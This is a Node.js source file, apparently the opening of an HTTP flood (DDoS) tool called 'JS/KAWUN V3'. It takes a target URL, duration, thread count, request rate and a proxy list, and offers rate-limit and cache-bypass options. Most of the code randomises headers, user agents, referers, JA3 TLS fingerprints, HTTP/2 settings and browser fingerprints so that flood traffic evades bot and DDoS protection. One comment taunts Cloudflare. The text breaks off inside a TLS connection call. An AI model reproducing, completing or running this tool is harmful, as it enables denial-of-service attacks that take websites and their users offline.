const crypto = require("crypto");
const fs = require('fs');
const url = require('url');
const cluster = require('cluster');
const http2 = require('http2');
const http = require('http');
const tls = require('tls');
const { timeStamp } = require("console");



let statusStats = {};
const workers = {};
let ratelimit = [];
let proxies = [];
let ipport = {};
process.on('uncaughtException', (e) => {});
process.on('unhandledRejection', (e) => {});
process.on("SIGHUP", () => 1);
process.on("SIGCHLD", () => 1);
require('events').EventEmitter.defaultMaxListeners = 0;
process.setMaxListeners(0);

const defaultCiphers = crypto.constants.defaultCoreCipherList.split(":");
const ciphers = "GREASE:" + [
    defaultCiphers[2],
    defaultCiphers[1],
    defaultCiphers[0],
    defaultCiphers.slice(3)
].join(":");
const colorsasciix = {
    reset: "\x1b[0m",
    bright: "\x1b[1m",
    dim: "\x1b[2m",
    underscore: "\x1b[4m",
    blink: "\x1b[5m",
    reverse: "\x1b[7m",
    hidden: "\x1b[8m",

    fg: {
        black: "\x1b[30m",
        red: "\x1b[31m",
        green: "\x1b[32m",
        yellow: "\x1b[33m",
        blue: "\x1b[34m",
        magenta: "\x1b[35m",
        cyan: "\x1b[36m",
        white: "\x1b[37m",
    },
    bg: {
        black: "\x1b[40m",
        red: "\x1b[41m",
        green: "\x1b[42m",
        yellow: "\x1b[43m",
        blue: "\x1b[44m",
        magenta: "\x1b[45m",
        cyan: "\x1b[46m",
        white: "\x1b[47m",
    }
};

if (process.argv.length < 7) {
    console.log(`${colorsasciix.fg.blue}Telegram ${colorsasciix.fg.white}: ${colorsasciix.fg.white}t.me/Rootkawun ${colorsasciix.fg.yellow}-${colorsasciix.fg.white} JS/KAWUN V3 ${colorsasciix.fg.yellow}- ${colorsasciix.fg.white}Date: 10/1/2026\n`)
    console.log(`${colorsasciix.fg.yellow}Usage    ${colorsasciix.fg.white}: ${colorsasciix.fg.white}node kawun ${colorsasciix.fg.blue}<${colorsasciix.fg.white}target${colorsasciix.fg.blue}>${colorsasciix.fg.white} ${colorsasciix.fg.blue}<${colorsasciix.fg.white}duration${colorsasciix.fg.blue}>${colorsasciix.fg.white} ${colorsasciix.fg.blue}<${colorsasciix.fg.white}threads${colorsasciix.fg.blue}>${colorsasciix.fg.white} ${colorsasciix.fg.blue}<${colorsasciix.fg.white}rate${colorsasciix.fg.blue}>${colorsasciix.fg.white} ${colorsasciix.fg.blue}<${colorsasciix.fg.white}proxylist${colorsasciix.fg.blue}>${colorsasciix.fg.white}`);
   console.log(`${colorsasciix.fg.yellow}Example  ${colorsasciix.fg.white}: ${colorsasciix.fg.white}node kawun https://google.com 90 5 45 kwn.txt --ratelimit true --debug true`);
    console.log(`${colorsasciix.fg.green}Options  ${colorsasciix.fg.white}:`)
   
    console.log(`${colorsasciix.fg.cyan} --debug      ${colorsasciix.fg.white} Enable debugging`)
    console.log(`${colorsasciix.fg.cyan} --redirect   ${colorsasciix.fg.white} Enable redirecting`)
    console.log(`${colorsasciix.fg.cyan} --ratelimit  ${colorsasciix.fg.white} Handle 403/429 ratelimiting`)
    console.log(`${colorsasciix.fg.cyan} --cache      ${colorsasciix.fg.white} Enable cache bypass`)

    
    
    process.exit(0);
}

const target = process.argv[2];
const duration = parseInt(process.argv[3]);
const threads = parseInt(process.argv[4]);
const rate = parseInt(process.argv[5]);
const proxyfile = process.argv[6] || 'proxy.txt';
const parsed = url.parse(target);

function loadProxies() {
    if (proxies.length === 0) {
        const data = fs.readFileSync(proxyfile, 'utf-8');
        proxies = data.toString().replace(/\r/g, '').split('\n').filter(Boolean);
    }
    return proxies;
}

function getOption(flag) {
    const index = process.argv.indexOf(flag);
    return index !== -1 && index + 1 < process.argv.length ? process.argv[index + 1] : undefined;
}

const options = {
    debug: getOption('--debug') === 'true',
    redirect: getOption('--redirect') === 'true',
    ratelimit: getOption('--ratelimit') === 'true',
    query: getOption('--query') === 'true',
    end: parseInt(getOption('--end')) || null,
    stealth: getOption('--stealth') === 'true',
    adaptive: getOption('--adaptive') === 'true'
};

const langHeader = [
    "en-US,en;q=0.9",
    "id-ID,id;q=0.9",
    "en-GB,en;q=0.9",
    "id-ID,id;q=0.7",
    "en-US,en;q=0.5",
    "id-ID,id;q=0.8",
    "en-US,en;q=0.9",
    "id-ID,id;q=0.5",
    "en-GB,en;q=0.9",
    "en-US,en;q=0.5",
    "id-ID,id;q=0.9",
    "en-US;en;q=0.8",
    "tr-TR,tr;q=0.9",
    "zh-CN,zh;q=0.9",
    "zh-TW,zh;q=0.9",
    "id-ID,id;q=0.9",
    "ja-JP,ja;q=0.9",
    "ko-KR,ko;q=0.9",
    "id-ID,id;q=0.9",
    "th-TH,th;q=0.9",
    "vi-VN,vi;q=0.9",
    "ms-MY,ms;q=0.9",
    "hi-IN,hi;q=0.9",
    "tl-PH,tl;q=0.9",
    'nl-NL,nl;q=0.9',
    'nn-NO,nn;q=0.9',
    'or-IN,or;q=0.9',
    'pa-IN,pa;q=0.9',
    'pl-PL,pl;q=0.9',
    'pt-BR,pt;q=0.9',
    'pt-PT,pt;q=0.9',
    "id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7",
    "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7",
    "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7",
    "zh-TW,zh;q=0.9,en-US;q=0.8,en;q=0.7",
    "ja-JP,ja;q=0.9,en-US;q=0.8,en;q=0.7",
    "ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7",
    "th-TH,th;q=0.9,en-US;q=0.8,en;q=0.7",
    "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
    "ms-MY,ms;q=0.9,en-US;q=0.8,en;q=0.7",
    "hi-IN,hi;q=0.9,en-US;q=0.8,en;q=0.7",
    "tl-PH,tl;q=0.9,en-US;q=0.8,en;q=0.7"
];

function randomlangHeader() {
    return langHeader[Math.floor(Math.random() * langHeader.length)];
}

const encodingHeader = [
    'gzip, deflate, br, zstd',
    'gzip, deflate, br',
    'gzip, deflate',
    "gzip;q=1.0, deflate;q=0.6, br;q=0.8",
    "gzip;q=1.0, compress;q=0.5, br;q=0.1",
    "compress, gzip",
    "deflate, gzip",
    "compress",
    "identity"
];

function randomencodingHeader() {
    return encodingHeader[Math.floor(Math.random() * encodingHeader.length)];
}

const userAgents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 12_5_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.1.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_7_9 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_7_9 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/120.0.6099.112 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/123.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/121.0.6167.100 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/124.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/121.0.6167.100 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/124.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/121.0.6167.100 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/124.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/121.0.6167.100 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/124.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/537.36 (KHTML, like Gecko) CriOS/125.0.6322.80 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/126.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.289 Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.5615.138 Safari/537.36 Edg/112.0.1722.64",
    "Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.129 Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.3; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.129 Safari/537.36 Edg/113.0.1774.35",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6261.94 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.161 Safari/537.36 Edg/121.0.2277.137",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.71 Safari/537.36 OPR/106.0.4998.70",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.199 Safari/537.36 Brave/120.1.63.153",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Vivaldi/6.1.3035.111 Chrome/120.0.6099.110 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chromium/120.0.6099.71 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.86 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.86 Safari/537.36 Edg/123.0.2420.65",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.58 Safari/537.36 OPR/107.0.5045.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.59 Safari/537.36 Brave/123.1.66.103",
   // "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
   // "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
   // "DuckDuckBot/1.0; (+http://duckduckgo.com/duckduckbot.html)",
    //"Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
    //"Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
    //"Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.159 YaBrowser/23.9.4.652 Yowser/2.5 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/117.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) UCBrowser/13.4.0.1306 Chrome/78.0.3904.108 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Maxthon/5.3.8.2000 Chrome/89.0.4389.128 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) CocCocBrowser/112.0.180 Chrome/106.0.5249.119 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:32.0) Gecko/20100101 Firefox/32.0 PaleMoon/32.4.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:60.0) Gecko/20100101 SeaMonkey/2.53.13",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Lunascape/6.15.1.27574 Chrome/100.0.4896.75 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Iron/119.0.6000.0 Chrome/119.0.6000.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Comodo_Dragon/118.0.0.0 Chrome/118.0.5993.89 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Epic/105.0.5195.102 Chrome/105.0.5195.102 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Slimjet/38.0.9.0 Chrome/102.0.5005.63 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.59 Safari/537.36 Avast/123.0.2277.103",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.6167.160 Safari/537.36 OPR/106.0.4998.74",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:112.0) Gecko/20100101 Firefox/112.0 Waterfox/4.1.4",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0 LibreWolf/124.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) BeakerBrowser/1.2.0 Chrome/96.0.4664.110 Safari/537.36"
];

function maymuncukrootkawunxx() {
    return userAgents[Math.floor(Math.random() * userAgents.length)];
}





const refererList = [
  "https://www.google.com/",
  "https://news.google.com/",
  "https://mail.google.com/",
  "https://www.youtube.com/",
  "https://chrome.google.com/webstore/",
  "https://calendar.google.com/",
  "https://translate.google.com/",
  "https://drive.google.com/",
  "https://maps.google.com/",
  "https://play.google.com/",
  "https://www.mozilla.org/",
  "https://support.mozilla.org/",
  "https://addons.mozilla.org/",
  "https://developer.mozilla.org/",
  "https://blog.mozilla.org/",
  "https://hacks.mozilla.org/",
  "https://monitor.firefox.com/",
  "https://lockwise.firefox.com/",
  "https://relay.firefox.com/",
  "https://accounts.firefox.com/",
  "https://www.apple.com/",
  "https://support.apple.com/",
  "https://www.icloud.com/",
  "https://apps.apple.com/",
  "https://www.macrumors.com/",
  "https://www.apple.com/safari/",
  "https://www.apple.com/ios/",
  "https://developer.apple.com/",
  "https://www.apple.com/newsroom/",
  "https://www.apple.com/retail/",
  "https://www.microsoft.com/",
  "https://www.bing.com/",
  "https://outlook.live.com/",
  "https://www.office.com/",
  "https://support.microsoft.com/",
  "https://account.microsoft.com/",
  "https://www.xbox.com/",
  "https://www.skype.com/",
  "https://www.msn.com/",
  "https://copilot.microsoft.com/",
  "https://cn.bing.com/",
  "https://images.bing.com/",
  "https://www.bing.com/news",
  "https://www.bing.com/videos",
  "https://www.bing.com/maps",
  "https://www.bing.com/shop",
  "https://www.bing.com/search?q=weather",
  "https://www.bing.com/translator",
  "https://duckduckgo.com/",
  "https://www.qwant.com/",
  "https://www.yandex.com/",
  "https://search.yahoo.com/",
  "https://www.ecosia.org/",
  "https://startpage.com/",
  "https://search.brave.com/",
  "https://www.baidu.com/",
  "https://www.naver.com/",
  "https://searx.be/"
];

function randomrefererList() {
    return refererList[Math.floor(Math.random() * refererList.length)];
}

const acceptHeaders = [
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.7",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.5",
  "application/json, text/javascript, */*; q=0.01",
  "application/json, text/plain, */*",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.5,application/json;q=0.8",
  "text/html, application/xml;q=0.9, image/webp, *;q=0.7",
  "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.6,application/json;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.6,application/json;q=0.8",
  "application/json, text/plain, */*",
  "application/json, text/javascript, */*; q=0.01",
  "application/json, text/plain, */*",
  "application/json;q=0.9, text/plain;q=0.8, */*;q=0.7",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8,application/json;q=0.9",
  "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.7,application/json;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8,application/json;q=0.9",
  "text/html, application/xhtml+xml, application/xml;q=0.9,image/webp,*/*;q=0.8,application/json;q=0.8",
  "application/json, text/plain, */*",
  "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.7",
  "application/json, text/plain, */*;q=0.7"
];

function randomAccept() {
  return acceptHeaders[Math.floor(Math.random() * acceptHeaders.length)];
}
const colorsascii = {
    reset: "\x1b[0m",
    bright: "\x1b[1m",
    dim: "\x1b[2m",
    underscore: "\x1b[4m",
    blink: "\x1b[5m",
    reverse: "\x1b[7m",
    hidden: "\x1b[8m",

    fg: {
        black: "\x1b[30m",
        red: "\x1b[31m",
        green: "\x1b[32m",
        yellow: "\x1b[33m",
        blue: "\x1b[34m",
        magenta: "\x1b[35m",
        cyan: "\x1b[36m",
        white: "\x1b[37m",
    },
    bg: {
        black: "\x1b[40m",
        red: "\x1b[41m",
        green: "\x1b[42m",
        yellow: "\x1b[43m",
        blue: "\x1b[44m",
        magenta: "\x1b[45m",
        cyan: "\x1b[46m",
        white: "\x1b[47m",
    }
};





function shuffle(array) {
    for (let i = array.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [array[i], array[j]] = [array[j], array[i]];
    }
    return array;
}

// Inclusive random integer
function getRandomInt(min, max) {
    min = Math.ceil(min);
    max = Math.floor(max);
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function generateJA3Fingerprint() {
    const ciphers = [
        'TLS_AES_128_GCM_SHA256',               // 0x1301
        'TLS_AES_256_GCM_SHA384',               // 0x1302
        'TLS_CHACHA20_POLY1305_SHA256',         // 0x1303
        'TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256', // 0xC02B
        'TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256',   // 0xC02F
        'TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384', // 0xC02C
        'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384',   // 0xC030
        'TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256', // 0xCCA9
        'TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256',   // 0xCCA8
        'TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA',     // 0xC013
        'TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA'      // 0xC014
    ];

    const signatureAlgorithms = [
        'ecdsa_secp256r1_sha256',
        'rsa_pss_rsae_sha256',
        'rsa_pkcs1_sha256',
        'ecdsa_secp384r1_sha384',
        'rsa_pss_rsae_sha384',
        'rsa_pkcs1_sha384'
    ];


    const curves = [
        'X25519',      // 0x001D
        'secp256r1',   // 0x0017
        'secp384r1'    // 0x0018
    ];
    // BASLIYCAM SIMDI CHROME 140 A HE 

    const extensions = [
        '0',      // server_name // BOK
        '5',      // status_request
        '10',     // supported_groups
        '13',     // signature_algorithms
        '16',     // alpn
        '18',     // signed_certificate_timestamp
        '23',     // extended_master_secret
        '27',     // compress_certificate
        '35',     // session_ticket
        '43',     // supported_versions
        '45',     // psk_key_exchange_modes
        '51',     // key_share
        '65281',  // renegotiation_info
        '17513'   // application_settings
    ];


    const shuffledCiphers = shuffle([...ciphers]).slice(0, Math.floor(Math.random() * 4) + 6);
    const shuffledSigAlgs = shuffle([...signatureAlgorithms]).slice(0, Math.floor(Math.random() * 2) + 3);
    const shuffledCurves = shuffle([...curves]);
    const shuffledExtensions = shuffle([...extensions]).slice(0, Math.floor(Math.random() * 3) + 10);

    return {
        ciphers: shuffledCiphers,
        signatureAlgorithms: shuffledSigAlgs,
        curves: shuffledCurves,
        extensions: shuffledExtensions
    };
}

function generateHTTP2Fingerprint() {
    const settings = {
    HEADER_TABLE_SIZE: [4096, 16384],
    ENABLE_PUSH: [0, 1],
    MAX_CONCURRENT_STREAMS: [500, 1000],
    INITIAL_WINDOW_SIZE: [65535, 262144],
    MAX_FRAME_SIZE: [16384, 65536],
    MAX_HEADER_LIST_SIZE: [8192, 32768],
    ENABLE_CONNECT_PROTOCOL: [0, 1]
};
    
    const http2Settings = {};
    for (const [key, values] of Object.entries(settings)) {
        http2Settings[key] = values[Math.floor(Math.random() * values.length)];
    }
    
    return http2Settings;
}
const ja3Fingerprint = generateJA3Fingerprint();
const http2Fingerprint = generateHTTP2Fingerprint();
function generateBrowserFingerprint() {
    const screenSizes = [
        { width: 1366, height: 768 },
        { width: 1920, height: 1080 },
        { width: 2560, height: 1440 }
    ];

    const languages = [
        "en-US,en;q=0.9",
        "en-GB,en;q=0.8",
        "es-ES,es;q=0.9",
        "fr-FR,fr;q=0.9,en;q=0.8",
        "de-DE,de;q=0.9,en;q=0.8",
        "zh-CN,zh;q=0.9,en;q=0.8"
    ];

    const webGLVendors = [
        { vendor: "Google Inc. (Intel)", renderer: "ANGLE (Intel, Intel(R) UHD Graphics 620, Direct3D11 vs_5_0 ps_5_0)" },
        { vendor: "Google Inc. (NVIDIA)", renderer: "ANGLE (NVIDIA, NVIDIA GeForce RTX 3060, Direct3D11 vs_5_0 ps_5_0)" },
        { vendor: "Google Inc. (AMD)", renderer: "ANGLE (AMD, AMD Radeon RX 580, Direct3D11 vs_5_0 ps_5_0)" }
    ];

    const tlsVersions = ['771', '772', '773'];
    const extensions = ['45', '35', '18', '0', '5', '17513', '27', '10', '11', '43', '13', '16', '65281', '65037', '51', '23', '41'];

    const screen = screenSizes[Math.floor(Math.random() * screenSizes.length)];
    const selectedWebGL = webGLVendors[Math.floor(Math.random() * webGLVendors.length)];
    let vergi_man = getRandomInt(126, 133); 

    const userAgent = `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${vergi_man}.0.0.0 Safari/537.36`;
    const canvasSeed = crypto.createHash('md5').update(userAgent + 'canvas_seed').digest('hex');
    const canvasFingerprint = canvasSeed.substring(0, 8);
    const bokluwebgl = crypto.createHash('md5').update(selectedWebGL.vendor + selectedWebGL.renderer).digest('hex').substring(0, 8);

    const generateJA3 = () => {
        const version = tlsVersions[Math.floor(Math.random() * tlsVersions.length)];
        const cipher = ja3Fingerprint.ciphers.join(':'); 
        const extension = extensions[Math.floor(Math.random() * extensions.length)];
        const curve = "X25519:P-256:P-384";
        const ja3 = `${version},${cipher},${extension},${curve}`;
        return crypto.createHash('md5').update(ja3).digest('hex');
    };
    // AL LAN CF SIMDI GORELIM HTTP DDOSMUYMUŞ NEYMIŞ

    return {
        screen: {
            width: screen.width,
            height: screen.height,
            availWidth: screen.width,
            availHeight: screen.height,
            colorDepth: 24,
            pixelDepth: 24
        },
        navigator: {
            language: languages[Math.floor(Math.random() * languages.length)],
            languages: ['en-US', 'en'],
            doNotTrack: Math.random() > 0.7 ? "1" : "0",
            hardwareConcurrency: [2, 4, 6, 8, 12, 16][Math.floor(Math.random() * 6)],
            userAgent: userAgent,
            sextoy: `"Google Chrome";v="${vergi_man}", "Chromium";v="${vergi_man}", "Not?A_Brand";v="24"`, // sec-ch-ua
            deviceMemory: 8,
            maxTouchPoints: 10,
            webdriver: false,
            cookiesEnabled: true
        },
        plugins: [
            Math.random() > 0.5 ? "PDF Viewer" : null,
            Math.random() > 0.5 ? "Chrome PDF Viewer" : null,
            Math.random() > 0.5 ? { name: "Chrome PDF Plugin", filename: "internal-pdf-viewer", description: "Portable Document Format" } : null
        ].filter(Boolean),
        timezone: -Math.floor(Math.random() * 12) * 60,
        webgl: {
            vendor: selectedWebGL.vendor,
            renderer: selectedWebGL.renderer,
            fingerprint: bokluwebgl
        },
        canvas: canvasFingerprint,
        userActivation: Math.random() > 0.5,
        localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
        ja3: generateJA3()
    };
}
const fingerprint = generateBrowserFingerprint();
function createTLSSocket(parsed, socket) {
    const tlsVersions = ['TLSv1.3', 'TLSv1.2'];
    const selectedVersion = tlsVersions[Math.floor(Math.random() * tlsVersions.length)];

    const cipherSuites = [
        'TLS_AES_256_GCM_SHA384',
        'TLS_CHACHA20_POLY1305_SHA256',
        'TLS_AES_128_GCM_SHA256',
        'ECDHE-RSA-AES256-GCM-SHA384',
        'ECDHE-RSA-AES128-GCM-SHA256',
        'ECDHE-ECDSA-AES256-GCM-SHA384',
        'ECDHE-ECDSA-AES128-GCM-SHA256'
    ].join(':');

    const ellipticCurves = [
        'X25519', 
        'P-256', 
        'P-384', 
        'secp521r1'
    ].join(':');

    const signatureAlgorithms = [
        'ecdsa_secp256r1_sha256',
        'ecdsa_secp384r1_sha384',
        'rsa_pss_rsae_sha256',
        'rsa_pss_rsae_sha384',
        'rsa_pkcs1_sha256'
    ].join(':');

    const secureOptions = 
        crypto.constants.SSL_OP_NO_SSLv2 | 
        crypto.constants.SSL_OP_NO_SSLv3 | 
        crypto.constants.SSL_OP_NO_TLSv1 | 
        crypto.constants.SSL_OP_NO_TLSv1_1 |
        crypto.constants.SSL_OP_NO_COMPRESSION |
        crypto.constants.SSL_OP_CIPHER_SERVER_PREFERENCE;

    const ja3Fingerprint = generateJA3Fingerprint();

    return tls.connect(
{
                     socket: socket,
                     ALPNProtocols: ['h2', 'http/1.1'],
                     servername: parsed.host,
                     ciphers: ja3Fingerprint.ciphers.join(':'),
                     sigalgs: ja3Fingerprint.signatureAlgorithms.join(':'),
                     secureOptions: 
                         crypto.constants.SSL_OP_NO_SSLv2 |
                         crypto.constants.SSL_OP_NO_SSLv3 |
                         crypto.constants.SSL_OP_NO_TLSv1 |
                         crypto.constants.SSL_OP_NO_TLSv1_1 |
                         crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
                         crypto.constants.SSL_OP_CIPHER_SERVER_PREFERENCE |
                         crypto.constants.SSL_OP_LEGACY_SERVER_CONNECT |
                         crypto.constants.SSL_OP_COOKIE_EXCHANGE |
                         crypto.constants.SSL_OP_SINGLE_DH_USE |
                         crypto.constants.SSL_OP_SINGLE_ECDH_USE,
